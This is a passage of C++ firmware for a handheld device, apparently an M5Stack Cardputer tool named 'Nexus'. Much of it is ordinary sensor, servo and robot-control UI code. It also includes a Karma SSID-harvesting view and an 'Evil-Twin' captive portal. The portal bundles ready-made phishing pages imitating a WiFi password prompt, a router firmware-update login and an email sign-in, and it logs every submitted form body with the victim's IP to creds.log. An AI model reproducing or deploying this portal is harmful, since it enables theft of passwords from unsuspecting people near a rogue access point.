  canvas.setTextDatum(textdatum_t::bottom_left);
  canvas.setTextColor(C_DIM, C_BG);
  canvas.drawString("1-4 pick ;. us c ctr / SAVE t drv , bk", 8, H - 2);
  canvas.pushSprite(LMARGIN, 0);
}

static void draw_tbot() {
  if (g_tbot_screen == 0) draw_tbot_drive();
  else                    draw_tbot_trim();
}

static bool tbot_held(const char* buf, int n, char lo, char up) {
  for (int i = 0; i < n; i++) if (buf[i] == lo || buf[i] == up) return true;
  return false;
}
static void tick_tbot() {
  char cur[8]; int n = kb_scan_full(cur, 8, NULL);

  // edge-detect keys newly pressed since last tick (one-shot action keys)
  static char prev[8]; static int pn = 0;
  char nk[8]; int nn = 0;
  for (int i = 0; i < n; i++) {
    bool was = false;
    for (int j = 0; j < pn; j++) if (prev[j] == cur[i]) was = true;
    if (!was && nn < 8) nk[nn++] = cur[i];
  }
  memcpy(prev, cur, n); pn = n;

  if (g_tbot_screen == 0) {                 // DRIVE - hold to move
    int s = g_tbot_speed;
    int dir = 0;
    if      (tbot_held(cur, n, 'w', 'W')) dir = 1;
    else if (tbot_held(cur, n, 's', 'S')) dir = 2;
    else if (tbot_held(cur, n, 'a', 'A')) dir = 3;
    else if (tbot_held(cur, n, 'd', 'D')) dir = 4;
    uint32_t now = pdTICKS_TO_MS(xTaskGetTickCount());
    if (dir != g_tbot_dir || (dir != 0 && now - g_tbot_tx_at > 200)) {
      switch (dir) {
        case 1: tbot_send_drive( s,  s,  s,  s); break;
        case 2: tbot_send_drive(-s, -s, -s, -s); break;
        case 3: tbot_send_drive(-s,  s, -s,  s); break;  // spin left
        case 4: tbot_send_drive( s, -s,  s, -s); break;  // spin right
        default: tbot_send_stop(); break;
      }
      g_tbot_tx_at = now;
      if (dir != g_tbot_dir) g_ui_dirty = true;
      g_tbot_dir = dir;
    }
    for (int i = 0; i < nn; i++) {
      switch (nk[i]) {
        case ';': if (g_tbot_speed < 100) g_tbot_speed += 10; g_ui_dirty = true; break;
        case '.': if (g_tbot_speed > 10)  g_tbot_speed -= 10; g_ui_dirty = true; break;
        case 'h': tbot_send_emote(EMO_HAPPY);     break;
        case 'k': tbot_send_emote(EMO_LOVE);      break;
        case 'z': tbot_send_emote(EMO_SLEEPY);    break;
        case 'o': tbot_send_emote(EMO_SURPRISED); break;
        case 'n': tbot_send_emote(EMO_AUTO);      break;  // resume sensor mood
        case 'g': tbot_send_emote(EMO_WANDER_TOGGLE); break; // toggle wander
        case 'f': tbot_send_emote(EMO_FOLLOW_TOGGLE); break; // toggle follow
        case 't': {
          tbot_telem_t tt;
          if (tbot_telem_get(&tt)) for (int w = 0; w < 4; w++) g_tbot_us[w] = tt.us[w];
          g_tbot_screen = 1; g_tbot_dir = 0; tbot_send_stop(); g_ui_dirty = true; break;
        }
        case ',': case '`':
          tbot_send_stop(); tbot_link_end(); g_view = VIEW_MENU; g_last = nk[i]; g_tbot_dir = 0; break;
        default: break;
      }
    }
  } else {                                  // TRIM - edge on every key
    for (int i = 0; i < nn; i++) {
      char k = nk[i];
      switch (k) {
        case '1': g_tbot_wheel = 0; g_ui_dirty = true; break;
        case '2': g_tbot_wheel = 1; g_ui_dirty = true; break;
        case '3': g_tbot_wheel = 2; g_ui_dirty = true; break;
        case '4': g_tbot_wheel = 3; g_ui_dirty = true; break;
        case ';':
          g_tbot_us[g_tbot_wheel] += 10;
          if (g_tbot_us[g_tbot_wheel] > 2500) g_tbot_us[g_tbot_wheel] = 2500;
          tbot_send_set_us(g_tbot_wheel, g_tbot_us[g_tbot_wheel]); g_ui_dirty = true; break;
        case '.':
          g_tbot_us[g_tbot_wheel] -= 10;
          if (g_tbot_us[g_tbot_wheel] < 500) g_tbot_us[g_tbot_wheel] = 500;
          tbot_send_set_us(g_tbot_wheel, g_tbot_us[g_tbot_wheel]); g_ui_dirty = true; break;
        case 'c':
          g_tbot_us[g_tbot_wheel] = 1500;
          tbot_send_set_us(g_tbot_wheel, 1500); g_ui_dirty = true; break;
        case '/': case '\n': case '\r':
          tbot_send_save();
          g_tbot_saved_at = pdTICKS_TO_MS(xTaskGetTickCount()); g_ui_dirty = true; break;
        case 't': g_tbot_screen = 0; g_ui_dirty = true; break;
        case ',': case '`':
          tbot_send_stop(); tbot_link_end(); g_view = VIEW_MENU; g_last = k; break;
        default: break;
      }
    }
  }
}

// Two screens share VIEW_SERVO: g_servo_screen 0 = calibrate (raw us), 1 = roll.
static void draw_servo_cal() {
  canvas.fillSprite(C_BG);
  draw_statusbar("Servo Calib");
  canvas.setFont(&fonts::Font2);
  canvas.setTextDatum(textdatum_t::top_left);
  int y = LIST_Y;
  char l[48];
  canvas.setFont(&fonts::Font4);
  canvas.setTextColor(C_ACCENT, C_BG);
  snprintf(l, sizeof(l), "%d us", g_servo_us);
  canvas.drawString(l, 10, y);
  canvas.setFont(&fonts::Font2);
  canvas.setTextColor(C_TEXT, C_BG);
  snprintf(l, sizeof(l), "step  %d us", g_servo_steps[g_servo_stepi]);
  canvas.drawString(l, 10, y + 30);
  canvas.setTextColor(C_DIM, C_BG);
  canvas.drawString("1500=neutral  held live", 10, y + 48);
  int bx = 10, bw = W - 20, by = y + 70, bh = 8;
  canvas.drawRect(bx, by, bw, bh, C_DIM);
  int fill = (int)((float)(g_servo_us - SERVO_US_MIN) / (SERVO_US_MAX - SERVO_US_MIN) * (bw - 2));
  if (fill > 0) canvas.fillRect(bx + 1, by + 1, fill, bh - 2, C_ACCENT);
  canvas.setTextDatum(textdatum_t::bottom_left);
  canvas.setTextColor(C_DIM, C_BG);
  canvas.drawString(";. us  / step  c 1500  , bk", 8, H - 2);
  canvas.pushSprite(LMARGIN, 0);
}

static void draw_servo_roll() {
  canvas.fillSprite(C_BG);
  draw_statusbar("Servo Roll");
  canvas.setFont(&fonts::Font2);
  canvas.setTextDatum(textdatum_t::top_left);
  int y = LIST_Y;
  char l[48];
  canvas.setTextColor(C_ACCENT, C_BG);
  snprintf(l, sizeof(l), "angle  %d deg", (int)(g_servo_angle + 0.5f));
  canvas.drawString(l, 10, y);
  canvas.setTextColor(C_TEXT, C_BG);
  snprintf(l, sizeof(l), "speed  %d", g_servo_speed);
  canvas.drawString(l, 10, y + 18);
  snprintf(l, sizeof(l), "roll   %s", servo_roll_name(g_servo_roll));
  canvas.drawString(l, 10, y + 36);
  canvas.setTextColor(g_servo_run ? C_AMBER : C_DIM, C_BG);
  canvas.drawString(g_servo_run ? "RUNNING" : "stopped", 10, y + 54);
  int bx = 10, bw = W - 20, by = y + 74, bh = 8;
  canvas.drawRect(bx, by, bw, bh, C_DIM);
  int fill = (int)(g_servo_angle / 180.0f * (bw - 2));
  if (fill > 0) canvas.fillRect(bx + 1, by + 1, fill, bh - 2, C_ACCENT);
  canvas.setTextDatum(textdatum_t::bottom_left);
  canvas.setTextColor(C_DIM, C_BG);
  canvas.drawString("/ run  ;. spd  r roll  c ctr  , bk", 8, H - 2);
  canvas.pushSprite(LMARGIN, 0);
}

static void draw_servo() {
  if (g_servo_screen == 0) draw_servo_cal();
  else                     draw_servo_roll();
}

static void tick_servo_cal() {
  char k = kb_poll();
  if (!k) return;
  int step = g_servo_steps[g_servo_stepi];
  switch (k) {
    case ';':
      g_servo_us += step;
      if (g_servo_us > SERVO_US_MAX) g_servo_us = SERVO_US_MAX;
      servo_write_us(g_servo_us); g_ui_dirty = true; break;
    case '.':
      g_servo_us -= step;
      if (g_servo_us < SERVO_US_MIN) g_servo_us = SERVO_US_MIN;
      servo_write_us(g_servo_us); g_ui_dirty = true; break;
    case '/': case '\n': case '\r':
      g_servo_stepi = (g_servo_stepi + 1) % (int)(sizeof(g_servo_steps) / sizeof(g_servo_steps[0]));
      g_ui_dirty = true; break;
    case 'c': case 'C':
      g_servo_us = 1500; servo_write_us(g_servo_us); g_ui_dirty = true; break;
    case ',': case '`':
      servo_detach(); g_view = VIEW_MENU; g_last = k; break;
    default: break;
  }
}

static void tick_servo_roll() {
  if (g_servo_run) {
    if (g_servo_roll == 2) {                    // ends-snap: jump to an end, hold
      if (g_servo_dwell > 0) {
        g_servo_dwell--;
      } else {
        g_servo_angle = (g_servo_dir > 0) ? 180.0f : 0.0f;
        servo_write_angle(g_servo_angle);
        g_servo_dir = -g_servo_dir;
        g_servo_dwell = 30;                     // ~0.5 s at 16 ms/tick
        g_ui_dirty = true;
      }
    } else {                                    // sweep / wiggle: continuous bounce
      float lo = (g_servo_roll == 1) ? 60.0f : 0.0f;
      float hi = (g_servo_roll == 1) ? 120.0f : 180.0f;
      g_servo_angle += g_servo_dir * (float)g_servo_speed;
      if (g_servo_angle >= hi) { g_servo_angle = hi; g_servo_dir = -1; }
      if (g_servo_angle <= lo) { g_servo_angle = lo; g_servo_dir =  1; }
      servo_write_angle(g_servo_angle);
      g_ui_dirty = true;
    }
  }
  char k = kb_poll();
  if (!k) return;
  switch (k) {
    case '/': case '\n': case '\r':
      g_servo_run = !g_servo_run; g_servo_dwell = 0; g_ui_dirty = true; break;
    case ';':
      if (g_servo_speed < 12) { g_servo_speed++; }
      g_ui_dirty = true; break;
    case '.':
      if (g_servo_speed > 1) { g_servo_speed--; }
      g_ui_dirty = true; break;
    case 'r': case 'R':
      g_servo_roll = (g_servo_roll + 1) % 3; g_servo_dir = 1; g_servo_dwell = 0; g_ui_dirty = true; break;
    case 'c': case 'C':
      g_servo_run = false; g_servo_angle = 90.0f; servo_write_angle(90.0f); g_ui_dirty = true; break;
    case ',': case '`':
      g_servo_run = false; servo_detach(); g_view = VIEW_MENU; g_last = k; break;
    default: break;
  }
}

static void tick_servo() {
  if (g_servo_screen == 0) tick_servo_cal();
  else                     tick_servo_roll();
}

// ---------- Grove mini-OLED view ----------
// Composes the demo onto the external SSD1306 and mirrors a small status panel
// on the Cardputer. '/' cycles demo screens, ',' / backtick frees I2C and exits.
static void render_oled() {
  oled_clear();
  char l[40];
  uint32_t up = (pdTICKS_TO_MS(xTaskGetTickCount()) - g_oled_t0) / 1000;
  if (g_oled_screen == 0) {
    oled_text2x(4, 2, "NEXUS");
    oled_text(4, 26, "Grove mini-OLED");
    snprintf(l, sizeof(l), "I2C addr  0x%02X", oled_addr());
    oled_text(4, 38, l);
    snprintf(l, sizeof(l), "battery   %d%%", g_batt_pct);
    oled_text(4, 50, l);
  } else if (g_oled_screen == 1) {
    oled_text(4, 2, "UPTIME");
    snprintf(l, sizeof(l), "%lu", (unsigned long)up);
    oled_text2x(4, 26, l);
    oled_text(4, 52, "seconds");
  } else {
    oled_rect(0, 0, oled_width(), oled_height(), true);
    oled_text2x(18, 16, "HELLO");
    oled_text(26, 42, "from Nexus");
  }
  oled_show();
}

static void draw_oled() {
  render_oled();                 // push the demo to the external panel
  canvas.fillSprite(C_BG);
  draw_statusbar("OLED");
  canvas.setFont(&fonts::Font2);
  canvas.setTextDatum(textdatum_t::top_left);
  int y = LIST_Y;
  char l[48];
  canvas.setTextColor(C_ACCENT, C_BG);
  snprintf(l, sizeof(l), "Grove OLED  0x%02X", oled_addr());
  canvas.drawString(l, 10, y);
  canvas.setTextColor(C_TEXT, C_BG);
  canvas.drawString("SCL=G1  SDA=G2", 10, y + 20);
  const char* names[3] = { "banner", "uptime", "shapes" };
  snprintf(l, sizeof(l), "screen  %s", names[g_oled_screen]);
  canvas.drawString(l, 10, y + 38);
  canvas.setTextColor(C_DIM, C_BG);
  canvas.setTextDatum(textdatum_t::bottom_left);
  canvas.drawString("/ next screen   , exit", 8, H - 2);
  canvas.pushSprite(LMARGIN, 0);
}

static void tick_oled() {
  char k = kb_poll();
  if (!k) return;
  switch (k) {
    case '/': case '\n': case '\r':
      g_oled_screen = (g_oled_screen + 1) % 3; g_ui_dirty = true; break;
    case ',': case '`':
      oled_end(); g_view = VIEW_MENU; g_last = k; break;
    default: break;
  }
}

// ---------- Grove VL53L0X ToF view ----------
// Live single-shot distance on the Cardputer screen + a WALL/FLOOR/CLIFF zone
// readout. ; / . adjust the selected threshold, / switches near<->far,
// c resets min/max, , / backtick frees I2C and exits.
static const char* tof_zone(uint16_t mm, bool valid) {
  if (!valid)             return "----";
  if (mm <= g_tof_near)   return "WALL";
  if (mm >= g_tof_far)    return "CLIFF";
  return "FLOOR";
}

static void draw_tof() {
  canvas.fillSprite(C_BG);
  draw_statusbar("ToF");
  canvas.setFont(&fonts::Font2);
  canvas.setTextDatum(textdatum_t::top_left);
  int y = LIST_Y;
  char l[48];

  canvas.setTextColor(C_ACCENT, C_BG);
  snprintf(l, sizeof(l), "VL53L0X  0x%02X", tof_addr());
  canvas.drawString(l, 10, y);

  // big distance number
  canvas.setFont(&fonts::Font4);
  canvas.setTextColor(C_TEXT, C_BG);
  if (g_tof_valid) snprintf(l, sizeof(l), "%u mm", g_tof_mm);
  else             snprintf(l, sizeof(l), "-- mm");
  canvas.drawString(l, 10, y + 20);

  // zone label
  const char* z = tof_zone(g_tof_mm, g_tof_valid);
  uint16_t zc = (z[0] == 'W') ? C_AMBER : (z[0] == 'C') ? C_RED : C_ACCENT;
  canvas.setTextColor(zc, C_BG);
  canvas.drawString(z, 150, y + 20);

  canvas.setFont(&fonts::Font2);
  canvas.setTextColor(C_DIM, C_BG);
  if (g_tof_max >= g_tof_min)
    snprintf(l, sizeof(l), "min %u  max %u", g_tof_min, g_tof_max);
  else
    snprintf(l, sizeof(l), "min --  max --");
  canvas.drawString(l, 10, y + 50);

  // thresholds (selected one in accent)
  canvas.setTextColor(g_tof_edit == 0 ? C_ACCENT : C_DIM, C_BG);
  snprintf(l, sizeof(l), "near %d", g_tof_near);
  canvas.drawString(l, 10, y + 70);
  canvas.setTextColor(g_tof_edit == 1 ? C_ACCENT : C_DIM, C_BG);
  snprintf(l, sizeof(l), "far %d", g_tof_far);
  canvas.drawString(l, 120, y + 70);

  canvas.setTextDatum(textdatum_t::bottom_left);
  canvas.setTextColor(C_DIM, C_BG);
  canvas.drawString(";/. set  / pick  c zero  , exit", 8, H - 2);
  canvas.pushSprite(LMARGIN, 0);
}

static void tick_tof() {
  bool valid;
  uint16_t mm = tof_read_mm(&valid);
  if (valid != g_tof_valid || (valid && mm != g_tof_mm)) g_ui_dirty = true;
  g_tof_mm = mm; g_tof_valid = valid;
  if (valid) {
    if (mm < g_tof_min) g_tof_min = mm;
    if (mm > g_tof_max) g_tof_max = mm;
  }
  char k = kb_poll();
  if (!k) return;
  int* sel = (g_tof_edit == 0) ? &g_tof_near : &g_tof_far;
  switch (k) {
    case ';': *sel += 10; if (*sel > 4000) *sel = 4000; g_ui_dirty = true; break;
    case '.': *sel -= 10; if (*sel < 0)    *sel = 0;    g_ui_dirty = true; break;
    case '/': case '\n': case '\r':
      g_tof_edit ^= 1; g_ui_dirty = true; break;
    case 'c': case 'C':
      g_tof_min = 0xFFFF; g_tof_max = 0; g_ui_dirty = true; break;
    case ',': case '`':
      tof_end(); g_view = VIEW_MENU; g_last = k; break;
    default: break;
  }
}

// ---------- Grove MPU6050 IMU view ----------
// / cycles raw<->tilt, , / backtick sleeps the sensor and frees I2C.
static void draw_mpu() {
  canvas.fillSprite(C_BG);
  draw_statusbar("IMU");
  canvas.setFont(&fonts::Font2);
  canvas.setTextDatum(textdatum_t::top_left);
  int y = LIST_Y;
  char l[48];

  canvas.setTextColor(C_ACCENT, C_BG);
  snprintf(l, sizeof(l), "MPU6050 0x%02X  id %02X", mpu_addr(), mpu_whoami());
  canvas.drawString(l, 10, y);

  if (g_mpu_screen == 0) {
    canvas.setTextColor(C_DIM, C_BG);
    canvas.drawString("accel g", 10, y + 20);
    canvas.setTextColor(C_TEXT, C_BG);
    snprintf(l, sizeof(l), "%+.2f %+.2f %+.2f", g_mpu.ax, g_mpu.ay, g_mpu.az);
    canvas.drawString(l, 10, y + 36);
    canvas.setTextColor(C_DIM, C_BG);
    canvas.drawString("gyro deg/s", 10, y + 56);
    canvas.setTextColor(C_TEXT, C_BG);
    snprintf(l, sizeof(l), "%+.0f %+.0f %+.0f", g_mpu.gx, g_mpu.gy, g_mpu.gz);
    canvas.drawString(l, 10, y + 72);
    canvas.setTextColor(C_DIM, C_BG);
    snprintf(l, sizeof(l), "temp %.1f C", g_mpu.temp_c);
    canvas.drawString(l, 10, y + 92);
  } else {
    float amag  = sqrtf(g_mpu.ax*g_mpu.ax + g_mpu.ay*g_mpu.ay + g_mpu.az*g_mpu.az);
    float pitch = atan2f(g_mpu.ax, sqrtf(g_mpu.ay*g_mpu.ay + g_mpu.az*g_mpu.az)) * 57.2958f;
    float roll  = atan2f(g_mpu.ay, g_mpu.az) * 57.2958f;
    float gmag  = sqrtf(g_mpu.gx*g_mpu.gx + g_mpu.gy*g_mpu.gy + g_mpu.gz*g_mpu.gz);
    canvas.setFont(&fonts::Font4);
    canvas.setTextColor(C_TEXT, C_BG);
    snprintf(l, sizeof(l), "P%+.0f  R%+.0f", pitch, roll);
    canvas.drawString(l, 10, y + 20);
    canvas.setFont(&fonts::Font2);
    const char* st; uint16_t sc;
    if (amag > 1.4f || amag < 0.6f) { st = "MOVING";   sc = C_AMBER; }
    else if (gmag > 80.0f)          { st = "ROTATING"; sc = C_AMBER; }
    else                            { st = "STILL";    sc = C_ACCENT; }
    canvas.setTextColor(sc, C_BG);
    canvas.drawString(st, 10, y + 54);
    canvas.setTextColor(C_DIM, C_BG);
    snprintf(l, sizeof(l), "|a| %.2fg  |g| %.0f", amag, gmag);
    canvas.drawString(l, 10, y + 78);
  }

  canvas.setTextDatum(textdatum_t::bottom_left);
  canvas.setTextColor(C_DIM, C_BG);
  canvas.drawString("/ screen   , exit", 8, H - 2);
  canvas.pushSprite(LMARGIN, 0);
}

static void tick_mpu() {
  if (mpu_read(&g_mpu)) g_ui_dirty = true;   // live meter: redraw each sample
  char k = kb_poll();
  if (!k) return;
  switch (k) {
    case '/': case '\n': case '\r':
      g_mpu_screen ^= 1; g_ui_dirty = true; break;
    case ',': case '`':
      mpu_end(); g_view = VIEW_MENU; g_last = k; break;
    default: break;
  }
}


static void draw_karma() {
  canvas.fillSprite(C_BG);
  draw_statusbar("Karma ON");
  canvas.setFont(&fonts::Font2);
  canvas.setTextDatum(textdatum_t::top_left);
  int y = LIST_Y;
  char l[64];
  canvas.setTextColor(C_ACCENT, C_BG);
  snprintf(l, sizeof(l), "harvested  %d", karma_ssid_count());
  canvas.drawString(l, 10, y);
  canvas.setTextColor(C_DIM, C_BG);
  snprintf(l, sizeof(l), "sent %u   ch %u", (unsigned)karma_sent(), (unsigned)karma_channel());
  canvas.drawString(l, 10, y + 18);
  int n = karma_ssid_count();
  int rows = (H - 2 - (y + 40)) / 16;
  if (rows > 6) rows = 6;
  int start = n > rows ? n - rows : 0;   // show the most recent
  canvas.setTextColor(C_TEXT, C_BG);
  for (int i = 0; i < rows && start + i < n; i++) {
    char s[40];
    if (karma_ssid(start + i, s, sizeof(s)))
      canvas.drawString(s, 10, y + 40 + i * 16);
  }
  canvas.setTextDatum(textdatum_t::bottom_left);
  canvas.setTextColor(C_DIM, C_BG);
  canvas.drawString("d stop   , back", 8, H - 2);
  canvas.pushSprite(LMARGIN, 0);
}
static void tick_karma() {
  char k = kb_poll();
  if (!k) return;
  if (k == 'd' || k == 'D') { karma_stop(); g_ui_dirty = true; return; }
  if (k == ',' || k == '`') { karma_stop(); g_view = VIEW_MENU; g_last = k; }
}

// ======================= CAPTIVE PORTAL =======================
#define CAP_MAX      64
#define CAPTIVE_ROOT "/sites/captive"   // packed under the web root (sibling of /sites/sniff)
static sd_entry_t* g_cap = 0;
static int  g_cap_count = 0, g_cap_sel = 0, g_cap_top = 0;
static bool g_cap_sd = false;
static int  g_cred_seq = 0;
#define CRED_LOG CAPTIVE_ROOT "/creds.log"

// Built-in phishing page templates, dropped onto the SD by "g" in the page
// picker so the portal has something to serve. Each form POSTs to "/"; the
// POST handler captures the raw body regardless of field names.
static const char* const CAP_TPL_NAME[] = { "wifi.html", "router.html", "signin.html" };
static const char* const CAP_TPL_HTML[] = {
  // wifi.html -- "network password required"
  "<!doctype html><html><head><meta charset=utf-8>"
  "<meta name=viewport content=\"width=device-width,initial-scale=1\"><title>WiFi Login</title></head>"
  "<body style=\"font-family:sans-serif;max-width:360px;margin:40px auto;padding:0 16px\">"
  "<h2>Network Login</h2><p>This network is protected. Enter the WiFi password to connect.</p>"
  "<form method=POST action=/>"
  "<p><input name=password type=password placeholder=\"WiFi password\" style=\"width:100%;padding:10px;font-size:16px;box-sizing:border-box\"></p>"
  "<p><button style=\"width:100%;padding:12px;font-size:16px\">Connect</button></p>"
  "</form></body></html>",
  // router.html -- "router admin / firmware update"
  "<!doctype html><html><head><meta charset=utf-8>"
  "<meta name=viewport content=\"width=device-width,initial-scale=1\"><title>Router Admin</title></head>"
  "<body style=\"font-family:sans-serif;max-width:360px;margin:40px auto;padding:0 16px\">"
  "<h2>Router Administration</h2><p>A critical firmware update is required. Sign in to continue.</p>"
  "<form method=POST action=/>"
  "<p><input name=username placeholder=\"Admin username\" style=\"width:100%;padding:10px;font-size:16px;box-sizing:border-box\"></p>"
  "<p><input name=password type=password placeholder=\"Admin password\" style=\"width:100%;padding:10px;font-size:16px;box-sizing:border-box\"></p>"
  "<p><button style=\"width:100%;padding:12px;font-size:16px\">Update now</button></p>"
  "</form></body></html>",
  // signin.html -- generic email/password sign-in
  "<!doctype html><html><head><meta charset=utf-8>"
  "<meta name=viewport content=\"width=device-width,initial-scale=1\"><title>Sign in</title></head>"
  "<body style=\"font-family:sans-serif;max-width:360px;margin:40px auto;padding:0 16px\">"
  "<h2>Sign in</h2><p>Verify your account to access the internet.</p>"
  "<form method=POST action=/>"
  "<p><input name=email type=email placeholder=\"Email\" style=\"width:100%;padding:10px;font-size:16px;box-sizing:border-box\"></p>"
  "<p><input name=password type=password placeholder=\"Password\" style=\"width:100%;padding:10px;font-size:16px;box-sizing:border-box\"></p>"
  "<p><button style=\"width:100%;padding:12px;font-size:16px\">Continue</button></p>"
  "</form></body></html>",
};
#define CAP_TPL_N ((int)(sizeof(CAP_TPL_NAME) / sizeof(CAP_TPL_NAME[0])))

// Captive-portal POST capture -> append one line per submission to the SD log.
static void cp_capture(const char* body, const char* ip) {
  char line[640];
  int n = snprintf(line, sizeof(line), "#%d ssid=%s ip=%s %s\n",
                   ++g_cred_seq, g_cap_name, ip ? ip : "?", body ? body : "");
  if (n < 0) return;
  if (n >= (int)sizeof(line)) n = (int)sizeof(line) - 1;
  sd_append_file(CRED_LOG, line, n);
}

static bool ends_html(const char* n) {
  size_t l = strlen(n);
  return (l > 5 && !strcasecmp(n + l - 5, ".html")) ||
         (l > 4 && !strcasecmp(n + l - 4, ".htm"));
}

static void cap_free_list() {
  if (g_cap) { free(g_cap); g_cap = 0; }
}
static void cap_cleanup_sd() {
  cap_free_list();
  if (g_cap_sd) { sd_unmount(); g_cap_sd = false; }
}
static void cap_deploy_templates() {
  if (!g_cap_sd) return;
  for (int i = 0; i < CAP_TPL_N; i++) {
    char p[128];
    snprintf(p, sizeof(p), CAPTIVE_ROOT "/%s", CAP_TPL_NAME[i]);
    sd_write_file(p, CAP_TPL_HTML[i], -1);
  }
}

static void cap_open_picker() {
  g_cap_count = 0; g_cap_sel = 0; g_cap_top = 0;
  g_cap_sd = sd_mount();
  if (!g_cap_sd) { show_msg("EVIL-TWIN", "No SD card.\nNeed " CAPTIVE_ROOT "/*.html"); return; }
  sd_make_dir("/sites");            // web root; harmless if it exists
  sd_make_dir(CAPTIVE_ROOT);
  if (!g_cap) g_cap = (sd_entry_t*)malloc(sizeof(sd_entry_t) * CAP_MAX);
  if (!g_cap) { cap_cleanup_sd(); show_msg("EVIL-TWIN", "Out of memory."); return; }
  bool t; int n = sd_list(CAPTIVE_ROOT, g_cap, CAP_MAX, &t);
  int w = 0;
  for (int i = 0; i < n; i++)
    if (!g_cap[i].is_dir && ends_html(g_cap[i].name)) { if (w != i) g_cap[w] = g_cap[i]; w++; }
  g_cap_count = w;
  g_view = VIEW_CAPPICK;
}

static void cap_launch(int idx) {
  if (idx < 0 || idx >= g_cap_count) return;
  // The chosen file becomes the site index; the server streams it (and any
  // sibling asset) straight off SD, so there is no page buffer to allocate.
  char index[SD_NAME_MAX];
  snprintf(index, sizeof(index), "%s", g_cap[idx].name);
  cap_free_list();                  // picker list done; SD stays mounted for serving + cred log
  g_cred_seq = 0;
  wifi_net_cp_set_capture(cp_capture);
  if (!wifi_net_cp_start(g_cap_name, CAPTIVE_ROOT, index)) {
    show_msg("EVIL-TWIN", "Failed to start\ncaptive portal.");
    return;
  }
  g_view = VIEW_CAPTIVE;
}

static void cap_stop() {
  wifi_net_cp_stop();          // safe even if portal was never started
  wifi_net_cp_set_capture(0);
  cap_cleanup_sd();            // release the SD held open for serving + the cred log
}

static void draw_cappick() {
  canvas.fillSprite(C_BG);
  draw_statusbar("Evil-Twin: page");
  canvas.setFont(&fonts::Font2);
  if (g_cap_count == 0) {
    canvas.setTextColor(C_DIM, C_BG);
    canvas.setTextDatum(textdatum_t::top_left);
    canvas.drawString("no pages in " CAPTIVE_ROOT, 12, LIST_Y + 4);
    canvas.drawString("press g: add samples", 12, LIST_Y + 26);
  }
  for (int i = 0; i < VIS; i++) {
    int idx = g_cap_top + i;
    if (idx >= g_cap_count) break;
    int y = LIST_Y + i * ROW_H;
    bool sel = (idx == g_cap_sel);
    if (sel) canvas.fillRoundRect(4, y, W - 8, ROW_H - 2, 3, C_SELBG);
    canvas.setTextDatum(textdatum_t::top_left);
    canvas.setTextColor(C_TEXT, sel ? C_SELBG : C_BG);
    canvas.drawString(g_cap[idx].name, 12, y + 3);
  }
  canvas.setTextDatum(textdatum_t::bottom_left);
  canvas.setTextColor(C_DIM, C_BG);
  canvas.drawString("ret start  g pages  , back", 8, H - 2);
  canvas.pushSprite(LMARGIN, 0);
}

static void tick_cappick() {
  char k = kb_poll();
  if (!k) return;
  switch (k) {
    case ';': if (g_cap_sel > 0) g_cap_sel--; if (g_cap_sel < g_cap_top) g_cap_top = g_cap_sel; break;
    case '.': if (g_cap_sel < g_cap_count - 1) g_cap_sel++; if (g_cap_sel >= g_cap_top + VIS) g_cap_top = g_cap_sel - VIS + 1; break;
    case '/': case '\n': case '\r': if (g_cap_count > 0) cap_launch(g_cap_sel); break;
    case 'g': case 'G': cap_deploy_templates(); cap_open_picker(); break;
    case ',': case '`': cap_cleanup_sd(); g_view = VIEW_MENU; g_last = k; break;
    default: break;
  }
}

static void draw_captive() {
  canvas.fillSprite(C_BG);
  draw_statusbar("Evil-Twin ON");
  canvas.setFont(&fonts::Font2);
  canvas.setTextDatum(textdatum_t::top_left);
  int y = LIST_Y;
  char l[48];
  canvas.setTextColor(C_TEXT, C_BG);
  snprintf(l, sizeof(l), "ssid %s", g_cap_name); canvas.drawString(l, 10, y);
  canvas.setTextColor(C_DIM, C_BG);
  canvas.drawString("ip   192.168.4.1", 10, y + 18);
  canvas.setTextColor(C_ACCENT, C_BG);
  snprintf(l, sizeof(l), "clients  %d", wifi_net_ap_clients()); canvas.drawString(l, 10, y + 38);
  snprintf(l, sizeof(l), "hits     %d", wifi_net_cp_hits());    canvas.drawString(l, 10, y + 56);
  canvas.setTextColor(C_AMBER, C_BG);
  snprintf(l, sizeof(l), "saved    %d", wifi_net_cp_caps());    canvas.drawString(l, 10, y + 74);
  canvas.setTextDatum(textdatum_t::bottom_left);
  canvas.setTextColor(C_DIM, C_BG);
  canvas.drawString("d stop   , back", 8, H - 2);
  canvas.pushSprite(LMARGIN, 0);
}

static void tick_captive() {
  char k = kb_poll();
  if (!k) return;
  if (k == 'd' || k == 'D' || k == ',' || k == '`') {
    cap_stop();
    g_view = VIEW_MENU;
    g_last = k;
  }
}

// ---------- Main ----------
// ---------- Reader view (auto-scroll / page remote) ----------
// One "step" advances the read: WHEEL mode nudges the host scroll wheel
// (wheel -1 = page down), KEY mode taps Down arrow. Back steps reverse it.
static void reader_step(bool forward) {
  if (!hid_connected()) return;
  if (g_rd_mode == 0) {
    hid_mouse(0, 0, 0, forward ? -1 : 1);   // wheel: -1 reads downward
  } else {
    uint8_t keys[6] = {0};
    keys[0] = forward ? 0x51 : 0x52;        // 0x51 Down arrow, 0x52 Up arrow
    hid_key(0, keys);
    g_rd_key_held = true;                    // released next tick for a clean tap
  }
}

static void reader_wake() {
  if (!g_rd_blank) return;
  g_rd_blank = false;
  display.wakeup();
  display.setBrightness(g_brightness);
  g_ui_dirty = true;   // force a full redraw on the next loop
}
static void reader_blank() {
  if (g_rd_blank) return;
  g_rd_blank = true;
  display.setBrightness(0);
  display.sleep();
}
static void tick_reader() {
  char h[8];
  int n = kb_scan_full(h, 8, NULL);
  uint32_t now = xTaskGetTickCount();

  // Any keypress wakes a blanked screen and is otherwise swallowed, so the
  // waking press does not also toggle scroll / change speed. Refreshes the
  // idle timer. Auto-scroll keeps running below while the screen stays dark.
  if (n > 0) g_rd_last_act = now;
  if (g_rd_blank && n > 0) { reader_wake(); return; }

  // release a KEY-mode arrow pressed on the previous tick (clean key taps)
  if (g_rd_key_held) { uint8_t z[6] = {0}; hid_key(0, z); g_rd_key_held = false; }

  if (exit_pressed(h, n)) { g_rd_auto = false; reader_wake(); leave_screen(); return; }

  // b edge: toggle the screen blank (battery saver); scrolling is unaffected
  static bool b_prev = false;
  bool bk = held_has(h, n, 'b');
  if (bk && !b_prev) { if (g_rd_blank) reader_wake(); else reader_blank(); }
  b_prev = bk;

  // space edge: toggle hands-free auto-scroll
  static bool sp_prev = false;
  bool sp = held_has(h, n, ' ');
  if (sp && !sp_prev) { g_rd_auto = !g_rd_auto; g_rd_acc = 0; g_ui_dirty = true; }
  sp_prev = sp;

  // m edge: WHEEL <-> KEY output mode
  static bool m_prev = false;
  bool mk = held_has(h, n, 'm');
